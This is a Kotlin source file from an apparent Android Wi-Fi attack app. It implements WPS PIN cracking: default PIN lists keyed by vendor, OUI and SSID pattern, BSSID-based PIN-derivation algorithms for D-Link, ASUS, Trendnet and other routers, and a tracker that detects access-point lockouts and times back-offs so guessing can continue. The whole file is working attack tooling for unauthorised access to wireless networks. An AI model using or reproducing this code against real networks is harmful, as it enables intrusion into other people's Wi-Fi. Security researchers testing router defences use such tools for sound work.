package li.power.app.wifitandroid.dot11.wsc

import li.power.app.wifitandroid.dot11.*

object WpsPins {
    val COMMON_PINS = listOf("12345670", "00000000", "12345678", "11111111", "20172527", "28296607", "88888888", "10000005")
    private val MODEL_PINS: Map<String, List<String>> get() = WpsPinDb.MODEL_PINS
    private val OUI_ALGOS: Map<String, List<String>> get() = WpsPinDb.OUI_ALGOS
    private val VENDOR_FALLBACK_PINS: List<Pair<Regex, List<String>>> = listOf(
        Regex("\\bcomtrend\\b", RegexOption.IGNORE_CASE) to listOf("18811728", "20172527", "18836486", "49385052", "12715657"),
        Regex("\\badb\\b", RegexOption.IGNORE_CASE) to listOf("16538061", "88202907", "13409708", "47148826", "77828491"),
        Regex("\\bnetgear\\b", RegexOption.IGNORE_CASE) to listOf("12345670", "37380342", "42375852", "30022645", "49945386"),
        Regex("\\bd-?link\\b", RegexOption.IGNORE_CASE) to listOf("46264848", "20172527", "21464065", "68175542", "76229909"),
        Regex("\\bbelkin|arcadyan\\b", RegexOption.IGNORE_CASE) to listOf("12885381", "25751118", "14989346", "53704825", "40770765"),
        Regex("\\btp-?link\\b", RegexOption.IGNORE_CASE) to listOf("12345678", "61116597", "11997870", "41236079", "54080812"),
        Regex("\\bhuawei\\b", RegexOption.IGNORE_CASE) to listOf("12345670", "25905892", "12345678", "85275560", "24684323"),
        Regex("\\baskey\\b", RegexOption.IGNORE_CASE) to listOf("12345670", "20859978", "51327330", "23659391"),
        Regex("\\bzyxel\\b", RegexOption.IGNORE_CASE) to listOf("11866428", "38163289", "15843128", "66202240"),
        Regex("\\blinksys|cisco\\b", RegexOption.IGNORE_CASE) to listOf("70066647", "66026402", "04387411", "13317249"),
        Regex("\\bthomson|technicolor\\b", RegexOption.IGNORE_CASE) to listOf("67958146", "59762454", "74673841", "83712630"),
        Regex("\\bedimax\\b", RegexOption.IGNORE_CASE) to listOf("35611530", "58227046", "85521162"),
        Regex("\\bupvel\\b", RegexOption.IGNORE_CASE) to listOf("20854836", "43977680", "05294176"),
        Regex("\\btenda\\b", RegexOption.IGNORE_CASE) to listOf("40881768", "28818885", "01756401")
    )
    private val SSID_PATTERN_PINS: List<Pair<Regex, List<String>>> = listOf(
        Regex("^WLAN_[0-9A-Fa-f]{4}$") to listOf("12345670", "11866428", "18836486", "88478760"),
        Regex("^JAZZTEL_[0-9A-Fa-f]{2,4}$", RegexOption.IGNORE_CASE) to listOf("20329761", "12345670"),
        Regex("^MOVISTAR_[0-9A-Fa-f]{4}$", RegexOption.IGNORE_CASE) to listOf("12345670", "71537573"),
        Regex("^Dlink_[0-9A-Fa-f]{4}$", RegexOption.IGNORE_CASE) to listOf("20172527", "21464065"),
        Regex("^Vodafone[0-9A-Fa-f]{4}$", RegexOption.IGNORE_CASE) to listOf("71537573", "12345670"),
        Regex("^Orange-[0-9A-Fa-f]{4}$", RegexOption.IGNORE_CASE) to listOf("12345670")
    )

    fun fullPin(first4: String, middle3: String): String {
        val seven = first4 + middle3
        return seven + WscCrypto.pinChecksum(seven.toInt()).toString()
    }
    fun firstHalfProbe(first4: String): String = fullPin(first4, "000")
    fun joinHalves(first4: String, second4: String): String = first4 + second4
    fun splitPin(pin: String): Pair<String, String> = Pair(pin.take(4), pin.drop(4))

    private fun finalize(raw: Int): String {
        val seven = raw % 10_000_000
        val s = seven.toString().padStart(7, '0')
        return s + WscCrypto.pinChecksum(seven).toString()
    }

    private fun intFrom(b: ByteArray, from: Int): Long {
        var v = 0L
        for (i in from until b.size) v = (v shl 8) or (b.u8(i).toLong())
        return v
    }

    fun pin24(bssid: ByteArray): List<String> {
        val nic = intFrom(bssid, 3).toInt()
        return listOf(finalize(nic))
    }
    fun pinComputePin28(bssid: ByteArray): List<String> = listOf(finalize((intFrom(bssid, 2) and 0x0FFFFFFFL).toInt()))
    fun pinComputePin32(bssid: ByteArray): List<String> = listOf(finalize(intFrom(bssid, 2).toInt()))
    fun pinAirocon(b: ByteArray): List<String> {
        val raw = ((b.u8(0) + b.u8(1)) % 10) +
            ((b.u8(5) + b.u8(0)) % 10) * 10 +
            ((b.u8(4) + b.u8(5)) % 10) * 100 +
            ((b.u8(3) + b.u8(4)) % 10) * 1000 +
            ((b.u8(2) + b.u8(3)) % 10) * 10000 +
            ((b.u8(1) + b.u8(2)) % 10) * 100000 +
            ((b.u8(0) + b.u8(1)) % 10) * 1000000
        return listOf(finalize(raw))
    }
    private fun dlinkRaw(nicIn: Int): Int {
        var pin = nicIn xor 0x55AA55
        val nib = pin and 0x0F
        pin = pin xor ((nib shl 4) + (nib shl 8) + (nib shl 12) + (nib shl 16) + (nib shl 20))
        pin %= 10_000_000
        if (pin < 1_000_000) pin += (pin % 9) * 1_000_000 + 1_000_000
        return pin
    }
    fun pinDlink(b: ByteArray): List<String> = listOf(finalize(dlinkRaw(intFrom(b, 3).toInt())))
    fun pinDlink1(b: ByteArray): List<String> = listOf(finalize(dlinkRaw(((intFrom(b, 3) + 1) and 0xFFFFFF).toInt())))
    fun pinAsus(b: ByteArray): List<String> {
        val s = (1..5).sumOf { b.u8(it) }
        val digits = (0 until 7).joinToString("") { i -> (((b.u8(i % 6) + b.u8(5)) % (10 - (i + s) % 7))).toString() }
        return listOf(finalize(digits.toInt()))
    }
    fun pinInvnic(b: ByteArray): List<String> = listOf(finalize((intFrom(b, 3).toInt()) xor 0xFFFFFF))
    fun pinTrendnet(b: ByteArray): List<String> = listOf(finalize(b.u8(3) * 10000 + b.u8(4) * 100 + b.u8(5)))

    fun pinsFor(bssid: ByteArray, ssid: String? = null, vendor: String? = null, model: String? = null): List<String> {
        val out = ArrayList<String>()
        // Tier 1: make/model exact match
        if (model != null) MODEL_PINS[model]?.let { out.addAll(it) }
        val oui = bssid.copyOfRange(0, 3).hex().uppercase()
        // Tier 2: OUI exact match (airgeddon + Default-WPS-PINs)
        WpsPinDb.OUI_PINS[oui]?.let { out.addAll(it) }
        // Tier 3: OUI-specific algorithm
        for (algo in OUI_ALGOS[oui] ?: emptyList()) {
            when (algo) {
                "zhao" -> out.addAll(pin24(bssid))
                "computepin_28" -> out.addAll(pinComputePin28(bssid))
                "computepin_32" -> out.addAll(pinComputePin32(bssid))
                "dlink" -> out.addAll(pinDlink(bssid))
                "dlink1" -> out.addAll(pinDlink1(bssid))
                "asus" -> out.addAll(pinAsus(bssid))
                "airocon" -> out.addAll(pinAirocon(bssid))
                "trendnet" -> out.addAll(pinTrendnet(bssid))
                "invnic" -> out.addAll(pinInvnic(bssid))
            }
        }
        // Tier 4: SSID pattern match
        if (ssid != null) {
            for ((pattern, pins) in SSID_PATTERN_PINS) {
                if (pattern.containsMatchIn(ssid)) out.addAll(pins)
            }
        }
        // Tier 5: vendor-specific algorithm & fallbacks
        val resolvedVendor = if (vendor.isNullOrEmpty()) (vendorFromOui(oui) ?: "") else vendor
        val lowVendor = resolvedVendor.lowercase()
        if (lowVendor.contains("dlink") || lowVendor.contains("d-link")) {
            out.addAll(pinDlink(bssid)); out.addAll(pinDlink1(bssid))
        } else if (lowVendor.contains("asus")) out.addAll(pinAsus(bssid))
        for ((pattern, pins) in VENDOR_FALLBACK_PINS) {
            if (pattern.containsMatchIn(resolvedVendor)) out.addAll(pins)
        }
        // Tier 6: broad chipset algorithms
        out.addAll(pin24(bssid)); out.addAll(pinAirocon(bssid))
        return out.distinct()
    }

    private fun vendorFromOui(oui: String): String? = li.power.app.wifitandroid.id.OuiDb.vendorForMac(oui.lowercase().chunked(2).joinToString(":"))
}

class WpsLockTracker(
    var strikeThreshold: Int = 3, var minWaitMs: Long = 30_000, var maxWaitMs: Long = 360_000,
    var initialWaitMs: Long = 60_000
) {
    var strikes = 0; var lockedSinceMs = 0L
    private val observedDurations = ArrayList<Long>()
    fun noteProgress() { strikes = 0 }
    fun noteRejectBeforePinAnswer() { strikes++ }
    fun noteSetupLocked() { strikes = strikeThreshold }
    fun isLocked(beaconLocked: Boolean): Boolean = beaconLocked || strikes >= strikeThreshold
    fun beginLock(nowMs: Long = System.currentTimeMillis()) { if (lockedSinceMs == 0L) lockedSinceMs = nowMs }
    fun endLock(nowMs: Long = System.currentTimeMillis()) {
        if (lockedSinceMs != 0L) { observedDurations.add(nowMs - lockedSinceMs); lockedSinceMs = 0L }
        strikes = 0
    }
    fun backoffMs(): Long {
        val learned = if (observedDurations.isNotEmpty()) (observedDurations.max() * 1.1).toLong() else initialWaitMs
        return learned.coerceIn(minWaitMs, maxWaitMs)
    }
}
